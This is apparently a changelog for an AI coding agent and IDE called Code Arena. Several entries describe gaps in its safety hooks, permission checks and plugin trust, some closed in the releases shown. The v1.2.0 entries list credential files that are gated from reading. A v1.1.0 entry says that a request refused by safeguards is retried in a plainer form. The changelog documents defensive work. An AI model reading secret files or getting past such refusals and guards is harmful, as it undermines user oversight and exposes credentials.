  width (the parts beside it give back first). The editor's area is drawn beside it only while it has a tab: it
  comes with the first file or diff opened and goes with the last tab closed. A Workflow layout kept by 1.6 gets
  this too; a layout chosen with the Move Pane commands is kept as chosen, and Coding mode is as it was.
- **No icon for Code Arena's window in the Linux taskbar.** GNOME on Wayland shows a window's icon only from the applications menu's entry named by the window's id (`code-arena`), which only `code-arena install` wrote, and the install script does not run it. An entry an older `code-arena install` wrote stayed as it was, with `Icon=utilities-terminal` and no icon files. The IDE now makes them right as it starts: it writes the entry and the icons again when the entry is an older install's, and adds them (`~/.local/share/applications/code-arena.desktop` and the `hicolor` icons) when there is none and `install` was never run, once, so `code-arena uninstall` stays undone. An entry of your own is left as it is, and a build's program (in a cargo `target` folder) writes nothing. No desktop shortcut or file manager menu is added; `code-arena install` still adds those.
- **Anthropic's 4.6 and later models asked to think were refused.** Any level of thinking on such a model through
  your own Anthropic key was sent as a token budget, which its 4.7 and later models refuse (400). They are now sent adaptive
  thinking with the level as its effort (`xhigh` and `max` where the model takes them, the nearest lower one where
  it does not), and 4.7 and later show their thinking summarized. Off sends nothing: on its 5 models that think
  by themselves, it does not stop them. Older models keep the budget.
- **A level chosen for some providers was dropped without a word.** A server of your own (vLLM, llama.cpp,
  LiteLLM), DeepSeek, OpenRouter, Mistral and Ollama were sent no level whatever was chosen. Their models now offer
  no level, only Default, unless the provider says how it takes one: `"thinking": "kwargs"` in its entry in
  credentials.json sends the level as Arena's gateway does (`chat_template_kwargs`, for a server that renders the
  model's template), `"effort"` as `reasoning_effort`.
- **Default did not mean Arena's default.** On Arena's models Default sent nothing, so the model's template chose,
  not the level Arena's web chat uses. It now sends Arena's default level (its chat config's `defaultThinking`, when
  it is one of its presets), to the session's sub-agents and summaries too. **This changes what Default does** on
  Arena's models: choose a level to have another.
- **A guard that did not answer let the call through.** A PreToolUse hook past its `timeout`, killed, or that
  could not start (a script that is not there reads as exit code 126 or 127 from the shell) was only said, and the
  call ran; so did a prompt under such a UserPromptSubmit hook and a commit under a PreCommit hook. They are now
  blocked, with why. **A guard of yours that sometimes times out now blocks**: give it `"onFailure": "continue"` to
  keep it advisory. `"onFailure": "block"` (or `"failClosed": true`, as other agents write it) blocks on any failure,
  an exit code other than 0 and 2 too; other moments only say a hook failed. `continue: false` at PreToolUse now
  blocks the call (the later hooks were skipped and the call ran); at Stop it lets the turn stop, as with other
  agents. A hook's stdout and stderr are read 1 MiB each at most (more stdout is a failure, as a deny cut short
  would read as nothing), and what reaches the model of a hook's reason or context is 10,000 characters each at most
  (a PostToolUse hook's words, as before, within the result's budget, the rest kept by a handle).
- **A project could turn on a plugin of yours by another name.** A plugin's name comes from its manifest, and a
  project's `compat.agents` decided which manifests were read: a project naming an agent made a plugin that calls
  itself, in that agent's `.NAME-plugin/plugin.json`, by the name of one you enabled answer to it, so its hooks, MCP
  servers and commands ran with no question. Plugins are now read with the agents your own settings name, in the
  session, the IDE's Plugins and `code-arena plugin`, and so is their `${NAME_PLUGIN_ROOT}`. A project's
  `plugins.enabled` was, and stays, refused (it is yours alone, as the setting's help now says; it said a project may
  enable more): what it asks for is now named, for you to enable yourself.

- **A guard killed under its shell let the call through.** A hook line runs under `sh`, which (as dash does) tells a
  program it started that was killed, segfaulted or aborted as exit code 128 and the signal: such a PreToolUse,
  UserPromptSubmit or PreCommit guard is now taken as killed and fails closed. A PreToolUse rewrite that gives only
  `file_path` (as it was sent) and the fields it changes keeps the call's `path`.
- **What the prompt hooks guard went past them.** `/btw` and `/recap` sent the person's words to the model without
  the UserPromptSubmit hooks, and a message those hooks block had already gone to Arena's recall and could have become
  a chat's title. The hooks now see the words first, in the terminal, the IDE and `-p`, and run once.
- **Farzan's project rule had gaps.** `/sync all` sent other sessions of the folder to Arena outside any project; it
  now puts each in its own project (its own, the folder's, `arena.project`) and leaves those on Arena's models that
  have none. `/context` no longer asks Arena's tokenizer while the session waits for a project. A project kept for
  the folder or set in `arena.project` is checked against your projects in Arena at the start: one deleted, mistyped
  or given by its name holds Arena's models, saying what is wrong (with the id when it was the name), instead of
  running in no project. A message waits for that check 8 s at most.
- **A provider was sent a level of thinking it does not take.** `agent.thinking` (or `--thinking`, or an assistant)
  at `max` or `xhigh` with an OpenAI-kind provider's model sent `reasoning_effort: "max"` and every turn failed; the
  nearest lower level it offers is sent.
- **A slow Arena chat config held each terminal start.** Without providers of your own, `code-arena`, `-p`, `/new` and
  `/resume` waited up to 8 s for Arena's chat config only to read its levels of thinking; they now use the kept ones
  and keep the answer for the next start.
- **Import took more than it should.** An MCP server whose address holds a token in its path or fragment (in `url`,
  its arguments, its command or its variables) is left for you to add, `codeArena.checkCommand` is left as settings
  that name programs are, and snippets, prompt files and skills are read 200 files and 16 MB a folder at most.
- **A .vsix with a wide letter in one name could end the IDE.** Such an entry is read as any other instead of
  stopping the IDE's driver.

### :arrow_up: Deps updates

- mermaid-rs-renderer 0.3.1 (MIT), with fontdb 0.23.0, json5 1.3.8 and ucd-trie 0.1.8: 2.9 MB more in the Linux release binary (65.1 MB in 1.6.1). Release builds now link with whole-program LTO, so the binary is 64.1 MB, smaller than 1.6.1's.

## v1.6.1 (2026-12-14)

Fixes to hooks and to what a project's files can make run. Two behaviour changes: a project's `compat.agents` no longer turns on the hooks or status line in your home folder, and trusting a project's hooks needs them to have been listed to you.

### :bug: Bugs fixed

- **A project could turn on hooks and a status line of your home folder.** A project's `compat.agents` made `~/.NAME/settings.json` run its hooks and its status line with no trust asked. They now run only for the agents your own settings name; a session says when the project names one of yours that stays off.
- **`/hooks trust` could trust hooks you never saw.** It trusted whatever the files held at that moment. In the terminal, the IDE's chat, the Harness view and Trust Project Hooks it now trusts only what was listed: if nothing was, or the hooks changed since, nothing is trusted and they are listed again. The native window's question shows the commands. Trust already given is kept, except for hooks with `args`, which are asked again: before, they were neither run nor listed.
- **A later hook's `allow` took away an earlier `ask`.** Of several hooks' answers, deny now wins over ask, and ask over allow; an unknown value is ignored.
- **Exit code 2 did not block when the hook printed JSON.** It now always blocks. A hook that fails is no longer taken at its word when it allows a call or rewrites its input.
- **A hook's time limit did not cover a hook that never read its input.** A large call could hold the turn until the program ended.
- **A hook's `args` were ignored.** With `args` (an array of strings) the command is now run as a program with them and no shell (an empty list leaves the shell line as before); `args` of another kind adds no hook and is said.
- **Installing over an enabled plugin said it still had to be enabled.** It now says that it replaced an enabled plugin of the same name, and that the new version is used from the next session.

### :boom: Breaking changes & Deprecations

- **A project's `compat.agents` no longer turns on your home folder's hooks or status line.** Name the agent in your own `settings.json` to have them.
- **Trusting a project's hooks requires having seen them listed.** A script that sends `/hooks trust` alone is first given the list; send `/hooks` before it, or `/hooks trust` twice.
- **A project's hooks with `args` are asked about again**, even where they were trusted before.

### Known limits

- A hook that runs past its time limit, is killed or cannot start (a program with `args` that is not found, too) does not block.
- A child a hook leaves behind that holds its output open loses the hook's exit code 2.
- Hooks with `args` have not been run on Windows.
- A project's `plugins.enabled` still turns on an installed plugin's hooks and MCP servers with no trust asked.
- The window's trust question was not seen with a list too long for it, or in a light theme.

## v1.6.0 (2026-12-14)

Code Arena can be installed with one line and can update from GitHub when the Arena serves no builds, and the chat box is down to one row of controls.

### :rocket: Epics and highlights

- **Install and update without an Arena that serves builds.** `scripts/install.sh` (Linux, macOS) and `scripts/install.ps1` (Windows) are on each release from this one on and install it for one user, checked against its `SHA256SUMS`; the README gives the one-line commands. When the Arena serves no builds, Code Arena offers the latest GitHub release instead. If you have an older Code Arena, install this one once by hand.
- **The web page's permission card shows what you are allowing.** Up to 1.5.0 the card in the IDE's web page left out what the question came with, and showed "Always, this session" even where there was nothing to remember, when it then acted as a plain Yes.

### :sparkles: New features & Enhancements

- **Updates from GitHub when the Arena serves none.** An Arena from 8.2 on serves no Code Arena builds, and before, Check for Updates could only say so. Now, when the Arena answers that it serves none, or no Arena is signed in, Code Arena may contact github.com once a day: it reads the latest release's version from where `releases/latest` points (not GitHub's API), with a client of its own that sends no key, no Arena address and no version, over https, following redirects only to GitHub's own hosts. A newer release is offered as coming from GitHub and not signed by your Arena (`update_checked` says `source: "github"`); nothing installs until Update Now, which checks the archive against the release's `SHA256SUMS` (refused when its line is missing or does not match), takes only the files the package holds (no absolute path, no `..`, no link) and replaces `code-arena`, `code-arena-ide` and, on macOS, `Code Arena.app` together, putting the old ones back when any step fails. An Arena that answers with its builds stays the only source, and any other answer (a refused key, 403, 5xx, no answer in time, no network) is never a reason to ask GitHub. GitHub is never asked when the Arena's signing CA (`code-arena-signing-ca.pem`) is beside the program; whoever asks is told why, and where the releases are. Two settings turn it off: the new `update.github` (on by default) keeps Code Arena from contacting github.com, and `update.check` off asks no one unless you click Check for Updates or Update Now (then only the Arena, never github.com). The host of a window on another computer (`ide --stdio`) asks no one: the computer the window runs on is the one updated. `code-arena doctor` says which source applies. A failed look is kept for the day and said only to whoever asked.
- **One row under the chat box (native window).** A "+" button opens a menu with Attach Files, Tools, Other Providers and Thinking. The tools button and the thinking control stay in the row only when something is not at its default; the context ring shows its percentage from above 70% or at a warning level; the hint line shows only before the first message.
- **Quieter thread.** A failed turn is a tinted row, the plan bar goes once every step is done, bubbles are rounder, a code block's actions show under the pointer or the keys, and an edit's diffs are quiet rows.
- **The web page follows.** The column, the answer's footer, the permission card, the rows left by an answered question, the plan bar and the tool line now match the native window. Markdown and reasoning display, the code block header and the "+" menu are not changed on the web.
- An Arena that serves no Code Arena builds is said plainly, with where the releases are, and `code-arena doctor` has an `updates` line.

### :bug: Bugs fixed

- **The web page's permission card.** It shows the question's title, the call's other arguments, Laya's reading and risk, and "Always for this session" only when there is something to remember, with the sentence that says what that is.
- A Deny is said once, by its call's "Not allowed" line. A risky call's, a sub-agent's and a task's keep their own row.
- A followed thread stays at its end when the chat box grows, instead of leaving its last lines under the plan bar.
- **An Arena before 8.2 no longer offers its own, older Code Arena.** Arena 4.1 to 8.1 list their own version with the builds they serve, which are of the Code Arena it shipped then, and 8.1.0 compares as newer than 1.x. Those versions are no longer offered or installed; whoever asks is told why and where the releases are.
- **The `-static` build is the one a static (musl) program updates to,** as well as one built without the native window.

### Known limits at release

- The programs are not signed.
- The update from GitHub and the install scripts were tested against a server on the same computer with a stand-in release. No real download from GitHub was made before release, the Windows and macOS replacement steps were not run on those systems, and no SSH window was run.
- With the chat floated in its own window, the Tools popover opens in the main window, as in 1.4.0.
- In a narrow chat with both the tools button and the thinking control showing, the row under the box wraps to two.
- Shift+Tab in the chat box inserts an indent instead of moving the keys back.
- The screen and memory checks ran on Linux with the software renderer and a fake model only.

## v1.5.0 (2026-12-13)

The native window's chat keeps its memory in bounds with long answers and long turns, and reads as one calmer column.

### :rocket: Epics and highlights

- **A long answer no longer grows the native window without bound.** In 1.4.0 every block of a streamed answer was built and kept: a 100 KB answer grew the window by some 460 MB, and a 1 MB answer passed 3 GB with no key drawn. The chat now builds only an answer's last blocks, within a limit weighed by what each block is (a paragraph, a heading, a list item, a fenced block and its lines, a table's cells), and the blocks before them are one quiet row, "N earlier blocks · Show", which builds as many again. The answer's text stays whole, so copying and quoting it are as before. In one run of each with `scripts/ui/memory.sh`, the 100 KB answer grew the window by 38 MB (1.4.0: 459 MB) and the 1 MB answer by 68 MB, finished in under 10 s with keys still drawn (1.4.0: stopped at the run's 3 GB cap).
- **What the window takes away, it gives back.** The vendored UI library kept every removed view and all it held, so a cleared chat kept hundreds of megabytes. Removed views are now freed. After `/clear` the 100 KB run was 45 MB over its start (1.4.0: 463 MB).
- **A thread you have scrolled away from stops building new steps.** Read back while a long turn went on, every new step was built under the viewport, about 1 MB a step. Now, once some 96 blocks are drawn under the viewport, the steps after them are kept but not built, and the place you are reading does not move. A quiet row, "N newer steps · Show", builds the next of them, and "Jump to the latest" builds the end. A 300-step turn read scrolled up grew the window by 56 MB (1.4.0: 304 MB).

These numbers come from one run of each case on a software-rendered Linux build (Docker, Xvfb) with the scripted fake model, made just before the version was changed to 1.5.0.

### :sparkles: New features & Enhancements

- **A calmer chat.** The thread, the bars over the box and the box share one column at most 720 px wide, centred in a wider panel. A step's calls, its thinking and an opened call's head are one quiet row each, and file chips, the welcome cards and the bars over the box lose their borders. Thinking stays folded while the model thinks and opens on a click. The footer under an answer shows while the pointer is over the answer or the keys are on it (or once it was rated); the model, the time, the tokens and the cost are in the tooltip of an info icon.
- **One card asks for a permission.** A call that waits for you is said once, by its question's card, with what the call was asked with that the question does not already say (an edit's text, a command's other options). Allowing a call read as risky now leaves the quiet row "Allowed ...", which opens to what was asked, until the thread is made again (see Known limits); a plain Allow of any other call still leaves only the call's own line. Always leaves "Always allowed for this session: ...", and Deny leaves "Denied ...".
- `CODE_ARENA_MEMDIAG=1` makes the native window print one line of its memory counts to stderr each second (resident size, the allocator's bytes in use and free, views, layout nodes, signals, text layouts and caches, the chat's drawn steps). It is a diagnostic for maintainers and off by default.
- `scripts/ui/memory.sh` checks the window's memory and how soon a key is drawn with a 100 KB and a 1 MB streamed answer, dense code blocks, a long turn read scrolled up, 200 turns and 100 tabs, against budgets that 1.4.0 fails. `scripts/ui/perf.sh` finds the chat box, Send, Stop and "Jump to the latest" where 1.4 puts them, and `scripts/ui/chat-checks.sh` checks the chat by hand-like steps.

### :bug: Bugs fixed

- Tab from an answer's copy button to its thumbs no longer hides the footer, and the footer's info button can be reached with Tab.
- A second call like one already asked about, which waited before its own question came, has its card again; a turn's first step whose only call waits no longer leaves an empty row over its question.

### Known limits at release

- A single huge table, code fence or paragraph is still built whole: one table of 40 KB grows the window by about 300 MB.
- The memory and chat changes are in the native window only. The IDE's web page chat and the composer's toolbar are not changed yet.
- Shift+Tab in the chat box inserts an indent instead of moving the keys back, as it did before.
- Memory was measured on Linux with the software renderer and a fake model only: not on Windows or macOS, not with the GPU renderer, not with a live provider.
- The rows a permission card leaves ("Allowed ...", "Always allowed for this session: ...", "Denied ...") are not kept with the session: when the thread is made again (the window reconnects, you switch to another session and back) they are gone. They are not a record of what was allowed.

## v1.4.0 (2026-12-12)

### :sparkles: New features & Enhancements

- **The native window, seen on a screen and redone.** The editor, the side bars, the window's chrome and what floats over it have surfaces of their own in Code Arena Dark and Light, and secondary text and the focus ring read on each. Sizes, radii and shadows come from one set (`widgets/look.rs`) in the chat, the shell and the overlays. Buttons, the activity bar, the chat's links, chips and cards, and toasts are reached with Tab, pressed with Enter or Space and show a focus ring. The save question is a dialog of its own: Save is the default, Tab and the arrows move between its buttons and Escape cancels. The chat's toolbar wraps instead of cutting the model's name, its menus show what each choice does, a permission once answered is one line, and tools are named as "Run ls -la" and not as `run_shell`. The activity bar, at the side or at the top, puts the icons that do not fit under a "..." menu. Scroll bars are slim and round. The command palette sits under the title bar with the window dimmed behind it, toasts keep clear of the chat, floating parts have soft shadows (the software renderer drew them as hard slabs), Page Up and Page Down in a pick move by the rows in sight, and the empty editor and the title bar show the app's mark. Seen in dark and light in the software renderer at 1280x800 only: the GPU renderer, high-DPI screens, Windows, macOS and a walk of every control by keyboard have not been looked at.
- **Code Arena has its icon where the system shows programs.** On Windows `code-arena.exe` and `code-arena-ide.exe` carry it. On Linux a program file cannot carry one, so `code-arena install` puts it in your icon theme and the menu entries use it. On macOS the package holds `Code Arena.app`, and `code-arena install` makes one in `~/Applications`. The IDE's browser page has it as its tab's icon. On macOS the running window also sets it in the Dock (not yet seen on a Mac).
- **After a self-update from 1.3**, run `code-arena install` again: Linux and macOS get the icon from it, and on Windows the shortcuts and Explorer's menu item take it from `code-arena.exe` (the update replaces that program only, so `code-arena-ide.exe` stays without one).

### :bug: Bugs fixed

- On macOS `code-arena install` wrote Linux desktop files under `~/Library/Application Support`. It now makes `Code Arena.app`, and both `install` and `uninstall` take the old files away.
- Model routing: a route is now applied where the request is built, so Skip thinking and the fallback for an engine that ignores the thinking budget are no longer undone by a route that names a thinking level.
- A route with `thinking=off` now turns thinking off on Arena's gateway in the same request shape as the 1.2 skip-thinking path (`thinking_budget_tokens: 0`), not with the template's switch; that is expected to keep the server's prompt cache, but this has not been measured live in 1.4.0. A level other than the session's still changes the template's switches, so the server reads the whole prompt again; `/route` and the setting now say so. The 17 s to 11 s of 1.3.0 was measured with the old way and has not been measured again.
- The next model of a fallback list is asked only when nothing of an answer has been shown; for a request whose answer is not streamed to the screen (a summary, a second reading, memory, commits), part of an answer does not count. What counts as the model's failure now goes by the HTTP status: an unknown model (404, or a refusal of a model the server does not list) is followed by the next one, a rate limit (429) is not.
- A window too small for a route's model is asked of the model the request would have had, and no longer shrinks the session's window.
- A fallback model too small for the request, asked after the request's own model had failed, no longer compacts the conversation: the own model's failure is what is reported.
- A model named in a sub-agent's definition wins over a `turn` or `followup` route.
- A change of `agent.routes` takes effect in a running session, and routes that do not hold are listed among the settings' problems.
- `doctor` checks the folder it is asked about (`-C`, or the folder open in the IDE) and its repository's root; measures the instruction files the session actually reads, one by one and all together; reads `agents/` and `commands/` with their subfolders; reports a sub-agent name taken twice and a sub-agent whose tools do not exist; and no longer calls an error a skill that overrides a built-in or Arena one, or a name with capitals.
- `description: >` and `description: |` blocks, and values continued on indented lines, are read in the front matter of skills, sub-agents and commands, instead of the model being shown `>` or `|`.

## v1.3.0 (2026-12-10)

A model router that can turn thinking off for the steps that do not need it, a check of a folder's skills and agents, a smoother streamed answer in the web chat, and a revised look in the web page, the native window and the terminal.

### :rocket: Epics and highlights

- **Model routing.** The new `agent.routes` setting says, for a kind of request, which model answers it, how much it thinks and which models are asked when it fails. The kinds are `turn` (a step's first request), `followup` (a step after tool results), `wrapup`, `summary`, `second-reading`, `memory` and `commits`. A kind with no route is asked as before, so nothing changes until you write one. `/route` shows and changes them for one session (`/route followup thinking=off`, `/route summary model=small fallback=big`, `/route off`). A failure that is the model's (the server away, a stall) is followed by the next model of the fallback list; a bad key or a window that is too small is not asked again of another model. (In 1.3.0 a provider's unknown model, a 404, was not followed by the fallback, a rate limit still there after the tries was, and a stall after part of an answer appended the next model's answer to it: see 1.4.0.) On the measured server (Qwen3-4B, a six-file read turn, five runs each) a `followup` route with thinking off took the median from 17 s to 11 s: the first step of a turn still thinks. `/route` works in the IDE too.
- **A new look.** The web page has a design layer (tokens, hover, press and focus states, motion that respects reduced-motion, lifted overlays, a segmented mode switch), the native window has a shared set of sizes and colours (`widgets/look.rs`), and the terminal chat has an accent colour. The native window had not been seen on a screen by the people who changed it, and its surfaces did not step apart, much of it still used its own sizes, and its buttons could not be reached from the keyboard: see 1.4.0.

### :sparkles: New features & Enhancements

- `code-arena doctor` checks the current folder's skills, sub-agents, commands and instruction files, and says what the loader would drop without a word: a skill with no description, a skill name already taken, a file past 200 kB, a sub-agent that is never chosen. It also measures the characters of each part and warns past 6,000 (after harness2's validator, Google Research). In 1.3.0 it did not read them quite as the loader does: see 1.4.0.
- The web chat joins the words of a streamed answer into one update per frame. On the local server the page made 0.19 DOM updates per answer character, against 0.43 before (two different answers: an indication, not a controlled test). The terminal and the native window already did not need it.
- `crates/ca-agent/tests/speed.rs` times the agent loop with a model that answers at once: about 1 ms a request, flat as the history grows to 120 steps.

## v1.2.0 (2026-12-09)

Less time lost to the model server re-reading and to answers nobody waits for, and a usage log that says where the time goes. Reading a file that holds secrets now asks first.

### :rocket: Epics and highlights

- **Summaries keep the prompt cache.** On the measured server, asking for a summary with thinking switched off made the engine read the whole conversation again (about two minutes at 17,000 tokens). It is now asked in a way that keeps what the engine has already read.
- **Files that hold secrets are asked about before they are read.** See Breaking changes if a script reads one.

### :sparkles: New features & Enhancements

- A summary asked of Arena's gateway now keeps the session's thinking setting as it is sent and asks for no thinking in another way (`thinking_budget_tokens`): on the measured server a summary no longer re-reads the whole conversation.
- The two small requests made beside the conversation, the second reading of a proposed plan and the grouping of changes into commits, are now sent to Arena's gateway with thinking off and a smaller cap (800 tokens for the reading; 800 and 40 for each hunk, 4,000 at most, for the commits), so the model no longer thinks at length before these short answers. This changes what is sent to the model. An answer cut at the smaller cap is asked again with the room it had before (the reading only when no line of it ended, else its whole lines are kept), and half a line of a cut reading is no longer passed on after its whole lines. Models of your own providers are asked as before.
- Code completion no longer keeps the model busy with answers nothing waits for: a request is ended when you edit the text, when a turn begins and when completion is turned off, and after a turn the next one is asked after a short pause. Repeated failures (no answer, a time-out, a server's error) rest the asking for 30, 60, 120, 300 and then 600 seconds, and a model or route with no completions for 600 (any other refusal, which may be about the one file, rests it 30); turning completion off and on asks again at once, and so does choosing another model, signing in or out, or adding or removing a provider. What is sent to the model is as before.
- With two or more MCP servers, those that connect while the session waits for them now give their tools and notes to the model in the order they are configured, not the order they happened to connect in (and a tool that both Arena and Core Intel serve is then Arena's alone).
- Skip thinking asks Arena's gateway in the same way. If the model thinks on all the same, that request is ended and asked again with thinking switched off, and the rest of the turn is asked so.
- The usage log (`CODE_ARENA_USAGE_LOG`) now says what each request was for, which agent and session made it, the tokens read again, how long it took and waited, how much thinking text came back (a count, never the words), and writes a line for code completions. `scripts/quality/usage_report.py` prints which requests lost the prompt cache and why. The gate reports the same, and `gate.py run --thinking LEVEL` runs every task at one thinking level.

### :bug: Bugs fixed

- `PreCompact` hooks are told "manual" for `/compact` and "auto" for a compaction the agent starts; it was the other way round for `/compact` and the threshold.
- A compaction in the middle of a long turn runs the `PreCompact` hooks too.
- A read that a `PreToolUse` hook rewrites or answers with "ask" is now asked about when it was run together with other reads.
- The terminal asks one question at a time when sub-agents ask together.
- When a command's long output is cut, the lines listed as looking like errors take a failed test's or compiler's lines first (its name, what it compared and where, as cargo, pytest, unittest, jest, Go and rustc print them), and leave out lines that report a pass. Coloured output is listed much as before.

### :boom: Breaking changes & Deprecations

- `read_file` asks before it reads a file that holds secrets by its name: an environment file (not `.env.example` and the like), a private key, a key store, `.netrc`, `.pgpass`, `.pypirc` or `.git-credentials`. `--mode yolo`, an allow rule such as `read_file(*.env)` and "always" for that file let it through. `--mode yolo` does not cover the sub-agents of `run_steps`, loop runs, background agents or the reviewer: they need the allow rule (or ask, where they can). A run that cannot ask (`-p`) now refuses the read and names the rule, so a script that reads or rewrites such a file needs one.
- `grep` no longer searches those files, and says how many it left out. Commands, `run_code` and the `git` tool are not changed by this: they can still show them. `edit_file` no longer quotes their nearest lines when its text is not found. Every `.pem` and `.key` file counts, public certificates too.
- `@files` that you did not write are no longer attached: those in a sub-agent's task the model wrote, in a goal check the agent wrote down, in a check's result, in the note that a job ended, and in what Code Arena writes around your words in a plan's review. The model reads them with `read_file`. Those you write in a goal, its `--check` or `--when`, a plan's review, a loop or a background task still are.

### Live quality gate

Measured on 2026-12-09 against a self-hosted `Qwen3.8-27B-UD-Q4_K_XL`, one run of each task. A shortened gate: 6 runs, all passed.

- R6 at a 16,384 window: 3 of 3 tasks run passed (`r6-error-early`, `r6-rare-tool`, `r6-skill`). `r6-fanout`, the other R6 tasks and the 32,768 window were not run.
- T10: 3 of 3 tasks run passed (of 10).
- Summaries: 4 of 5 re-read 138 to 170 tokens, where the same kind of request re-read 12,319 before this release, and none of the 5 came with thinking text. The fifth re-read everything because a tool was loaded just before it, which changes the start of the request. One of the 5 was far shorter than any seen before (44 tokens); the run went on without redoing work and passed.
- No speed gain over whole runs is claimed: one run of each task varies too much to show one.
- Skip thinking and sub-agents had no live run on this release.

The runs were made with the build of commit `65f0bc95`; the one change after it is a test.

## v1.1.0 (2026-12-08)

Small context windows and long unattended runs: summaries with room to finish, compactions that leave room, fewer tools sent where the window is small, runs that wait out a gateway outage, and several ways the window could close on its own are gone.

### :rocket: Epics and highlights

- **Made for small windows.** A summary is asked for with thinking off and room to end, is asked again when cut, and one that cannot be made keeps the one before it. Under 32,768 tokens a compaction ends well below where the next would start, where the newest step allows, and under 40,000 tokens the tools sent whole are the core ones and `load_tools`.
- **Work is not lost to what is around it.** An unattended run waits out a gateway outage of up to ten minutes, two processes on one session store wait for each other instead of failing at once with "database is locked", and a plan step whose check can never match no longer holds a run for ever.

### :sparkles: New features & Enhancements

- In a window under 40,000 tokens only the core tools are sent whole: reading, writing, editing, listing and searching files, running commands, `plan`, `read_result`, `skill` and `task` (and `run_code` where the servers' tools are its functions). All the others are listed by name and loaded with `load_tools`, and each server's opening note keeps to a share of the window, the whole of it kept for `read_result`. To keep every tool whole, set `tools.onDemandChars` to `0`. A model whose window nothing has said keeps all its tools.
- `-p` runs, schedules and loop runs keep trying a gateway that is away (a refused connection, 502, 503 or 504) for `agent.outageWait` seconds, 600 by default, and say what they wait for; Stop and Ctrl+C end the wait. A chat tries as before, and a certificate that is not trusted or a name that does not resolve is not waited for.
- `CODE_ARENA_SANDBOX_HIDE` names more folders, written as `PATH` is, that the agent's sandboxed commands and full `run_code` runs cannot see. Only absolute paths count, and it needs the sandbox (`tools.sandbox`).
- The list of files a summary keeps says which lines of a partly read file were read and how often a file was changed, and goes on from one summary to the next. A cleared read points back to the file as it is now, not to a kept copy (a file that is gone keeps its text), and what was cleared has to be read again before the file is overwritten.
- The quality gate runs each task in a home of its own, without the person's MCP servers, hooks, plugins, sessions or memory files, counts runs lost to the gateway or the engine apart, to be made again by the next run of the gate, and has a `report` command that prints one table to publish. What comes with the login, such as Arena's tools and the account's memory, is still there. Its numbers from before this release do not compare with new ones.

### :bug: Bugs fixed

- A summary is asked for in fewer words and for its next steps first, so a cut no longer takes them before the rest, and in a small window older results are cleared before a summary is asked for, where every step used to summarize.
- The view of a large result fits the result budget of the window.
- Opening notes keep to their share when said again after a compaction, and come back after a rewind or when messages come in from the web.
- A request refused by Arena's safeguards right after a summary is asked once more with a plain summary instead of ending the turn.
- Two processes writing to one session store, or opening a new one at once, wait for each other.
- A plan check that goes on as a sentence no longer keeps its step from being done; a command check that has not passed is refused twice, then the step is taken as done and says that its check did not pass.
- Showing another view right after typing in Search no longer closes the app, and what was typed is still searched for.
- An editor window closed just as it was given the keys no longer closes the app.
- A compare moved to a window of its own no longer closes the app when that window is closed, and what is left of a closed compare no longer closes it on a split or a change of editor group.
- Turning the PET off and on again before its window was made no longer closes the app.
- Closing a floating or editor window now frees most of what it held. In one measurement of 300 windows opened and closed, memory grew by about 1 MB with each before and about 0.1 MB now; what is left is not explained.

### Known limits at release

- Two segmentation faults of 0.9.0 seen on Linux under Wayland with an NVIDIA GPU are not explained and not fixed in this release.

- At a 32,768 window only one of the six long tasks of the quality gate was run, and the t11 suite was not run.

### Live quality gate

Measured on 2026-12-08 against a self-hosted `Qwen3.8-27B-UD-Q4_K_XL`, one run of each task: all 17 passed.

- R6 at a 16,384 window: 6 of 6 tasks passed, with 9 compactions between them.
- R6 at a 32,768 window: 1 of 1 passed (`r6-rare-tool`, which needed no compaction there).
- T10: 10 of 10 passed.

The runs were made with the build of commit `411a133d`. The changes after it do not alter what is sent to the model: they are tests, fixes for the native windows and the version number. One run of each task is little evidence, and the time limits were three (T10) and five (R6) times the gate's own.

## v1.0.0 (2026-12-07)

The agent's memory, context and tool calls, brought to the level of the best coding harnesses: edits that land, a context that is sized from the room the window leaves, a memory that does not wait on a server, and calls that a weaker model gets wrong are recovered. 1.0 also ends the "formats may change before 1.0" promise: from here the formats are kept.

### :rocket: Epics and highlights

- **Edits that land.** `edit_file` forgives pasted line numbers and whitespace slips when exactly one place fits, names the nearest lines when nothing does, answers in one line, and takes several edits in one call, applied together or not at all. `write_file` replaces a file only once it was read whole, and `edit_file` says when the file changed since it was read.
- **What is wrong in the file, in the result of the write.** JSON, Python and JavaScript files are checked as they are written; in the IDE the language server's errors for the file come back with the result.
- **A context sized from its window.** Compaction, the kept tail, tool results and @-mentions are sized from the room above the fixed prefix, not from fixed numbers. Used results are condensed only under pressure, a turn's older results are cleared before any summary, a summary extends the request that was cached and takes a resumption shape, and a summary that follows another is merged into it.
- **Memory that does not wait.** A session starts from the cached note within 2 seconds instead of waiting on Arena, recall runs only when it can help and returns ranked sections of `.remember/`, writes survive an Arena outage, and session search ranks by relevance. After a turn that taught something, one short background request keeps it in `.remember/` and says so ("Remembered: …").
- **Calls a model gets wrong are recovered.** A tool call written as text (`<tool_call>`, `<function=…>`, bare JSON) is run when its markup ends the answer; a quote inside a code argument stays in its string; a call that cannot be parsed is shown where it went wrong.

### :sparkles: New features & Enhancements

- A built-in read-only `explore` sub-agent; sub-agents that may change the folder work one at a time, and every sub-agent has a step limit after which it is made to report. A sub-agent waiting for its turn can be stopped.
- Chat requests are tried again after 408, 429, 5xx and overloads, with `Retry-After`, doubling waits and jitter. A direct provider's models get the window they are known to have. Anthropic requests carry rolling cache marks.
- Repeated calls are seen over a window, in three levels, the last of which takes the tools away and asks for an answer; at the end of a turn a check of written code is asked for when tests were not run.
- The skills note lists the built-in skills by name on one line, the seven `vm_*` tools are offered through `load_tools` instead of sent in every request, and the system prompt has rules for tool choice, fixing a fault and what to report. Plan mode has a note of its own.
- Instruction files take 8% of a window under 128K, cut on a line with a note to read the rest; every folder from the root down is read. `/init` writes `ARENA.md` and starts the project's memory from the manifests.
- `grep` groups lines by file and takes `output`, `limit` and `literal`.
- The quality gate has a t11 suite of nine tasks (edit drift, several edits, diagnostics, memory), per-run metrics, a first-request byte pin and a memory eval.

### :boom: Breaking changes & Deprecations

- `write_file` refuses to replace a file that has content unless it was read whole in the session; appends, new files and empty files are exempt.
- The first request is about 100 bytes larger for `edit_file` and `grep`, and about 16% smaller in tokens on the T10 tasks of the quality gate.

### Known limits at release

- The quality gate was partial: T10 passed 10 of 10 on this build and on v0.9.0 (about 16% fewer prompt tokens), the first R6 task at a 16K window passed but took longer and compacted more often than v0.9.0, and the rest of R6 and the t11 suite had not finished. A 1.0.x release carries what the rest shows.
- The language-server diagnostics that `write_file` and `edit_file` return in the IDE have no passing test on Windows yet; the three tests that fake the server run on Linux and macOS only.

## v0.9.0 (2026-12-06)

